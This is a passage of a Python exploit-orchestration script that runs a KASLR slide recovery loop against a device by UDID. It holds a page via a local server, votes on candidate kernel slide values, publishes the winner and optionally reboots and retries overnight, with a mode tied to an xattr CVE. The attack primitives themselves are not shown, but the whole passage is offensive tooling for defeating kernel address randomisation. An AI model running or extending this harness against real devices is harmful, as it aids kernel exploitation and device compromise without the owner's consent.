        rec["slide"] = slide_hex
        rec["votes"] = votes
        rec["runner_up_votes"] = runner_votes
        rec["runner_up_slide"] = runner_slide_hex
        rec["chain_returns"] = len(returns)
        rec["chain_count"] = len(chain_details)
        rec["page_attempts"] = pnum
        rec["replicate_index"] = pnum
        rec["publish_verified"] = p_rec["publish_verified"]
        rec["publish_boot_match"] = p_rec["publish_boot_match"]
        rec["publish_post_boot_match"] = post_match
        rec["publish_boot_after"] = post_boot
        slide_success = True
        log("cycle %s replicate %s SLIDE %s votes=%s runner=%s returns=%s published=%s post_boot=%s" % (
            cycle, pnum, slide_hex, votes, runner_votes, len(returns),
            p_rec["publish_verified"], post_match))
        break

    rec["replicate_count"] = len(rec["pages"])
    rec["replicates"] = len(rec["pages"])
    rec["boot_reused"] = rec["replicate_count"] > 1
    if not slide_success and not rec.get("error"):
        rec["error"] = "no_slide_after_%s_pages" % REPLICATES_PER_BOOT
    return rec, slide_success


def run_slide_cycle(rec):
    """Current-boot mode: NO initial reboot; reuse/recover hold; get slide."""
    boot = wait_boot_id(6, 2.0)
    if not boot:
        rec.update({
            "error": "device_not_found",
            "detail": "no matching device / BootSessionID unreadable",
            "boot_outcome": "DEVICE_NOT_FOUND",
        })
        log("KASLR slide recovery: no matching device / BootSessionID "
            "unreadable (udid=%s); not rebooting" % UDID)
        return rec, True
    rec["boot_session"] = boot
    rec["boot_seconds"] = 0.0
    rec["boot_reused"] = True
    rec["replicates"] = 0
    rec["replicate_count"] = 0
    rec["boot_outcome"] = "UNKNOWN"

    pinfo = None
    if hold_marker_ready():
        pinfo = page_ready(6)
        if pinfo and page_matches(pinfo):
            log("KASLR slide recovery: reusing existing hold boot=%s S=%s" % (
                boot, pinfo.get("S")))
            rec["initial_hold_reused"] = True
            rec["hold_ok"] = True
            rec["hold_ok_at"] = now_iso()
            rec["hold_seconds"] = 0.0
            rec["S"] = pinfo.get("S") or ""
            rec["boot_outcome"] = "GOOD"
        else:
            pinfo = None

    base = ensure_server()
    rec["server_base"] = base

    if not rec.get("hold_ok"):
        rec["hold_verdicts"] = []
        last_verdict = "OTHER"
        last_detail = ""
        for ha in range(1, HOLD_ATTEMPTS + 1):
            rec["hold_attempts"] = ha
            rec["hold_started_at"] = now_iso()
            t_hold = time.time()
            hres = recover_hold(base)
            last_verdict = hres.get("verdict") or "OTHER"
            last_detail = hres.get("detail") or ""
            rec["hold_verdict"] = last_verdict
            rec["hold_detail"] = last_detail
            rec["hold_verdicts"].append({
                "attempt": ha, "verdict": last_verdict,
                "detail": last_detail, "rc": hres.get("rc"),
            })
            if hres.get("probeD"):
                rec["probeD"] = hres.get("probeD")
            if hres.get("ok"):
                pinfo = hres.get("info")
                rec["hold_ok"] = True
                rec["hold_ok_at"] = now_iso()
                rec["hold_seconds"] = round(time.time() - t_hold, 2)
                rec["S"] = pinfo.get("S") or ""
                rec["boot_outcome"] = "GOOD"
                break
            if last_verdict in ("D_ZERO", "BOOT_MISMATCH"):
                rec["boot_outcome"] = last_verdict
                log("KASLR slide recovery: current boot verdict=%s boot=%s" % (
                    last_verdict, boot))
                break
            log("KASLR slide recovery: hold attempt %s/%s failed "
                "verdict=%s detail=%s" % (
                    ha, HOLD_ATTEMPTS, last_verdict, last_detail))
        if not rec.get("hold_ok"):
            rec["error"] = "hold_failed"
            if rec.get("boot_outcome") not in ("D_ZERO", "BOOT_MISMATCH"):
                rec["boot_outcome"] = "HOLD_FAILED"
            log("KASLR slide recovery: no good hold on current boot "
                "(verdict=%s); not rebooting (use --overnight to reboot/reroll)"
                % (rec.get("hold_verdict") or rec.get("boot_outcome")))
            return rec, True

    cur_boot = wait_boot_id(2, 1.0)
    if not cur_boot or cur_boot != boot:
        rec.update({"error": "boot_mismatch",
                    "detail": "boot moved %s -> %s" % (boot, cur_boot),
                    "boot_outcome": "BOOT_MISMATCH"})
        log("KASLR slide recovery: boot moved %s -> %s; not rebooting" % (
            boot, cur_boot))
        return rec, True
    rec["boot_session"] = cur_boot
    S_expected = rec.get("S") or (pinfo or {}).get("S") or ""
    rec, slide_success = run_replicates(
        1, rec, base, cur_boot, pinfo, S_expected)
    if not slide_success:
        rec["error"] = rec.get("error") or "no_slide"
        log("KASLR slide recovery: no slide after %s replicate(s) on "
            "current boot; not rebooting" % len(rec.get("pages") or []))
        return rec, False
    return rec, False


def hold_after_slide(boot, S, slide_hex, rec):
    """Keep the process/page/server/slide alive after a verified publish."""
    log("KASLR HOLD slide=%s S=%s boot=%s -- holding page/slide; "
        "Ctrl-C to stop (no reboot)" % (slide_hex, S, boot))
    last_hb = time.time()
    while True:
        time.sleep(max(1.0, HOLD_POLL_S))
        marker = hold_marker_ready()
        now = time.time()
        if now - last_hb >= max(5.0, HOLD_HEARTBEAT_S):
            last_hb = now
            log("KASLR HOLD alive slide=%s S=%s boot=%s marker=%s" % (
                slide_hex, S, boot, marker))


def resolve_kernelcache_for_run(args):
    info = KCF.resolve_kernelcache(
        repo=REPO,
        explicit=getattr(args, "kernelcache", None),
        fetch=not getattr(args, "no_fetch", False),
        force=getattr(args, "force_fetch", False),
        log=log)
    return info


def main(argv=None):
    global KC
    parser = build_parser()
    args = parser.parse_args(argv)
    apply_config(args)
    if args.plan:
        print_plan(overnight=bool(getattr(args, "overnight", False)),
                   hold=bool(getattr(args, "hold", True)))
        return 0
    OUT.mkdir(parents=True, exist_ok=True)
    rotated = rotate_logs()
    if rotated:
        log("rotated logs over %s bytes: %s" % (
            LOG_MAX_BYTES, ", ".join(os.path.basename(p) for p in rotated)))
    try:
        kc_info = resolve_kernelcache_for_run(args)
    except Exception as exc:
        log("ERROR kernelcache unavailable: %s" % exc)
        return 2
    KC = kc_info.get("path") or KC
    log("kernelcache path=%s source=%s size=%s sha256=%s uuid=%s" % (
        KC, kc_info.get("source"), kc_info.get("size"),
        kc_info.get("sha256"), kc_info.get("uuid")))

    if getattr(args, "overnight", False):
        xm = xattr_meta()
        log("overnight KASLR loop starting pid=%s xattr_mode=%s (%s) "
            "max_cycles=%s replicates_per_boot=%s max_samples=%s pace_ms=%s "
            "preflight=%s cleanup=%s" % (
                os.getpid(), XATTR_MODE, xm["cve"], MAX_CYCLES,
                REPLICATES_PER_BOOT, MAX_SAMPLES, PACE_MS, PREFLIGHT, CLEANUP))
        cycle = 0
        bad_boots = 0
        while True:
            if MAX_CYCLES and cycle >= MAX_CYCLES:
                log("max cycles reached (%s), exiting" % MAX_CYCLES)
                return 0
            cycle += 1
            t_cycle = time.time()
            rec = {
                "cycle": cycle, "started_at": now_iso(), "pages": [],
                "xattr_mode": XATTR_MODE, "xattr_cve": xattr_meta()["cve"],
                "hold_ok": False, "hold_attempts": 0, "slide": None,
                "boot_session": "", "S": "",
            }
            try:
                rec, boot_bad = run_cycle(cycle, rec)
                if boot_bad:
                    bad_boots += 1
                rec["total_seconds"] = round(time.time() - t_cycle, 2)
                rec["ended_at"] = now_iso()
                summary = append_record(rec)
                log("cycle %s END slide=%s pages=%s total=%.1fs outcome=%s "
                    "totals(cycles=%s slides=%s hold_fail=%s page_misses=%s)" % (
                        cycle, rec.get("slide"), len(rec["pages"]),
                        rec["total_seconds"], rec.get("boot_outcome"),
                        summary["cycles"], summary["slides_found"],
                        summary["hold_failures"], summary["page_misses"]))
                if MAX_BAD_BOOTS > 0 and bad_boots >= MAX_BAD_BOOTS:
                    log("max bad boots reached (%s), exiting cleanly"
                        % MAX_BAD_BOOTS)
                    return 0
                time.sleep(3)
            except Exception as exc:
                rec["error"] = "exception: %r" % (exc,)
                rec["total_seconds"] = round(time.time() - t_cycle, 2)
                rec["ended_at"] = now_iso()
                try:
                    summary = append_record(rec)
                except Exception as exc2:
                    log("cycle %s record error %r" % (cycle, exc2))
                    summary = {}
                log("cycle %s EXCEPTION %r totals=%s" % (
                    cycle, exc, json.dumps(summary)[:300]))
                time.sleep(5)

    # Default: current-boot recovery -> slide -> hold.  NO initial reboot;
    # only reroll/reboot after a failed current-boot attempt, and never reboot
    # after a slide is published.
    existing = read_records()
    cycle = max([int(r.get("cycle") or 0) for r in existing] or [0]) + 1
    xm = xattr_meta()
    log("KASLR slide recovery starting pid=%s boot=current (no initial reboot) "
        "xattr_mode=%s (%s) replicates_per_boot=%s max_samples=%s pace_ms=%s "
        "cleanup=%s" % (
            os.getpid(), XATTR_MODE, xm["cve"], REPLICATES_PER_BOOT,
            MAX_SAMPLES, PACE_MS, CLEANUP))
    first_attempt = True
    attempts = 0
    failed_boots = 0
    while True:
        if MAX_CYCLES and attempts >= MAX_CYCLES:
            log("max recovery attempts reached (%s), exiting" % MAX_CYCLES)
            return 11
        attempts += 1
        t_cycle = time.time()
        rec = {
            "cycle": cycle, "mode": "kaslr", "started_at": now_iso(),
            "xattr_mode": XATTR_MODE, "xattr_cve": xattr_meta()["cve"],
            "pages": [], "hold_ok": False, "hold_attempts": 0,
            "slide": None, "boot_session": "", "S": "",
        }
        try:
            if first_attempt:
                rec, _bad = run_slide_cycle(rec)
                first_attempt = False
            else:
                log("KASLR slide recovery: rebooting and retrying "
                    "(attempt %s)" % attempts)
                rec, _bad = run_cycle(cycle, rec)
            rec["total_seconds"] = round(time.time() - t_cycle, 2)
            rec["ended_at"] = now_iso()
            summary = append_record(rec)
            if rec.get("slide"):
                log("KASLR slide recovery END slide=%s boot=%s S=%s votes=%s "
                    "published=%s total=%.1fs" % (
                        rec.get("slide"), rec.get("boot_session"),
                        rec.get("S"), rec.get("votes"),
                        rec.get("publish_verified"), rec["total_seconds"]))
                if getattr(args, "hold", True):
                    hold_after_slide(rec.get("boot_session") or "",
                                     rec.get("S") or "",
                                     rec.get("slide") or "", rec)
                return 0
            log("KASLR slide recovery attempt %s ended without slide "
                "outcome=%s error=%s pages=%s total=%.1fs" % (
                    attempts, rec.get("boot_outcome"), rec.get("error"),
                    len(rec.get("pages") or []), rec["total_seconds"]))
            if rec.get("error") == "device_not_found":
                log("KASLR slide recovery: device not found; not rebooting")
                return 2
            failed_boots += 1
            if MAX_BAD_BOOTS > 0 and failed_boots >= MAX_BAD_BOOTS:
                log("max failed boots reached (%s), exiting cleanly"
                    % MAX_BAD_BOOTS)
                return 11
            cycle += 1
            time.sleep(3)
        except KeyboardInterrupt:
            raise
        except Exception as exc:
            rec["error"] = "exception: %r" % (exc,)
            rec["total_seconds"] = round(time.time() - t_cycle, 2)
            rec["ended_at"] = now_iso()
            try:
                append_record(rec)
            except Exception:
                pass
            log("KASLR slide recovery attempt %s EXCEPTION %r" % (
                attempts, exc))
            cycle += 1
            time.sleep(5)


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        log("interrupted")
        sys.exit(130)
